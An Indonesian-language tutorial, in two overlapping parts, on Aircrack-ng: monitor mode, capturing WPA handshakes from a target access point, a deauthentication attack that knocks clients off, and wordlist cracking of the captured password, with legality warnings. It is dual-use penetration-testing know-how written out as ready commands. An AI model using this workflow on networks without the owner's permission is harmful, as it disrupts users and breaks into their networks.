Aircrack-ng adalah alat populer untuk menguji keamanan jaringan Wi-Fi. Berikut adalah beberapa perintah dasar untuk menggunakan Aircrack-ng:
---
### 1. **Mulai Mode Monitor**
   Sebelum menggunakan Aircrack-ng, interface Wi-Fi perlu berada dalam mode monitor.
   ```bash
   sudo airmon-ng start wlan0
   ```
   *Gantilah `wlan0` dengan nama interface Wi-Fi kamu.*
---
### 2. **Scan Jaringan Wi-Fi**
   Gunakan `airodump-ng` untuk memindai jaringan di sekitar:
   ```bash
   sudo airodump-ng wlan0mon
   ```
   *Gantilah `wlan0mon` dengan interface yang telah masuk mode monitor.*
---
### 3. **Tangkap Paket di Jaringan Target**
   Setelah menemukan jaringan target, tangkap paket dari jaringan tersebut menggunakan perintah ini:
   ```bash
   sudo airodump-ng -c <channel> --bssid <BSSID> -w <output_file> wlan0mon
   ```
   - `-c <channel>`: Saluran jaringan target.
   - `--bssid <BSSID>`: Alamat MAC jaringan target.
   - `-w <output_file>`: Nama file untuk menyimpan tangkapan paket.
   
   Contoh:
   ```bash
   sudo airodump-ng -c 6 --bssid 00:11:22:33:44:55 -w capture wlan0mon
   ```
---

### 4. **Melakukan Deauthentication Attack dengan Aireplay-ng**  
Memutus koneksi klien dari access point untuk menangkap handshake.  
#### Sintaks:
```bash
aireplay-ng --deauth <jumlah paket> -a <BSSID> -c <client MAC> <interface>

```
atau 
```bash
aireplay-ng --deauth <jumlah paket> -a <BSSID> <interface>
```
#### Contoh:
```bash
aireplay-ng --deauth 10 -a 00:11:22:33:44:55 -c AA:BB:CC:DD:EE:FF wlan0mon
```
atau
```bash
aireplay-ng --deauth 10 -a 00:11:22:33:44:55 wlan0mon
```
#### Deskripsi:
- **--deauth**: Jumlah paket yang dikirim.
- **-a**: BSSID dari access point.
- **-c**: MAC address dari klien.

---


### 5. **Gunakan Aircrack-ng untuk Memecahkan Kata Sandi**
   Setelah mendapatkan file `.cap` (tangkapan paket), gunakan Aircrack-ng untuk memecahkan kata sandi dengan file wordlist:
   ```bash
   sudo aircrack-ng -w <wordlist> -b <BSSID> <capture_file>.cap
   ```
   - `-w <wordlist>`: Path ke file wordlist (misalnya, `/usr/share/wordlists/rockyou.txt`).
   - `-b <BSSID>`: Alamat MAC jaringan target.
   - `<capture_file>.cap`: Nama file hasil tangkapan paket.

   Contoh:
   ```bash
   sudo aircrack-ng -w /usr/share/wordlists/rockyou.txt -b 00:11:22:33:44:55 capture.cap
   ```

### 6. **Hentikan Mode Monitor**
   Setelah selesai, keluar dari mode monitor:
   ```bash
   sudo airmon-ng stop wlan0mon
   ```

> **Catatan**: Penggunaan Aircrack-ng pada jaringan tanpa izin pemilik adalah ilegal. Pastikan kamu hanya menggunakan alat ini untuk tujuan keamanan pada jaringan milik sendiri atau jaringan yang kamu punya izin untuk uji coba.

---
---
---
---
---

## Aircrack-ng Wiki - Panduan Dasar

### Pendahuluan  
**Aircrack-ng** adalah kumpulan alat untuk menguji keamanan jaringan Wi-Fi. Berikut adalah perintah-perintah dasar yang dapat digunakan dalam pengujian.

---

### 1. **Menemukan Jaringan Wi-Fi dengan Airodump-ng**  
Perintah ini digunakan untuk memindai jaringan Wi-Fi di sekitar.  
#### Sintaks:
```bash
airodump-ng <interface>
```
#### Contoh:
```bash
airodump-ng wlan0
```
#### Deskripsi:
- **<interface>**: Nama interface Wi-Fi yang ingin digunakan.

---

### 2. **Mengumpulkan Data dengan Airodump-ng**  
Menangkap paket data untuk handshake.  
#### Sintaks:
```bash
airodump-ng --bssid <BSSID> --channel <channel> --write <output file> <interface>
```
#### Contoh:
```bash
airodump-ng --bssid 00:11:22:33:44:55 --channel 6 --write capture wlan0
```
#### Deskripsi:
- **--bssid**: MAC address dari access point.
- **--channel**: Saluran yang digunakan oleh access point.
- **--write**: Nama file untuk menyimpan hasil tangkapan.

---

### 3. **Melakukan Deauthentication Attack dengan Aireplay-ng**  
Memutus koneksi klien dari access point untuk menangkap handshake.  
#### Sintaks:
```bash
aireplay-ng --deauth <jumlah paket> -a <BSSID> -c <client MAC> <interface>
```
#### Contoh:
```bash
aireplay-ng --deauth 10 -a 00:11:22:33:44:55 -c AA:BB:CC:DD:EE:FF wlan0
```
#### Deskripsi:
- **--deauth**: Jumlah paket yang dikirim.
- **-a**: BSSID dari access point.
- **-c**: MAC address dari klien.

---

### 4. **Memecahkan Kata Sandi dengan Aircrack-ng**  
Menggunakan file handshake untuk memecahkan kata sandi dengan wordlist.  
#### Sintaks:
```bash
aircrack-ng -w <wordlist> -b <BSSID> <file capture>
```
#### Contoh:
```bash
aircrack-ng -w /usr/share/wordlists/rockyou.txt -b 00:11:22:33:44:55 capture-01.cap
```
#### Deskripsi:
- **-w**: Path ke file wordlist.
- **-b**: BSSID dari access point.
- **<file capture>**: File hasil tangkapan (contoh: `.cap`).

---

### 5. **Menemukan Interface Wireless**  
Melihat daftar interface wireless yang tersedia.  
#### Sintaks:
```bash
airmon-ng
```

---

### 6. **Mengaktifkan Mode Monitor dengan Airmon-ng**  
Mengaktifkan atau menonaktifkan mode monitor pada interface wireless.  
#### Mengaktifkan:
```bash
airmon-ng start <interface>
```
#### Contoh:
```bash
airmon-ng start wlan0
```
#### Menonaktifkan:
```bash
airmon-ng stop <interface>
```
#### Contoh:
```bash
airmon-ng stop wlan0mon
```

---

### 7. **Menghentikan Proses yang Konflik**  
Menghentikan proses yang mungkin mengganggu mode monitor.  
#### Sintaks:
```bash
airmon-ng check kill
```

---

### Catatan Penting  
- Pastikan Anda memiliki izin resmi untuk menguji jaringan Wi-Fi tertentu.  
- Penggunaan alat ini tanpa izin melanggar hukum di banyak negara.  

Selamat mencoba dengan tanggung jawab! 😊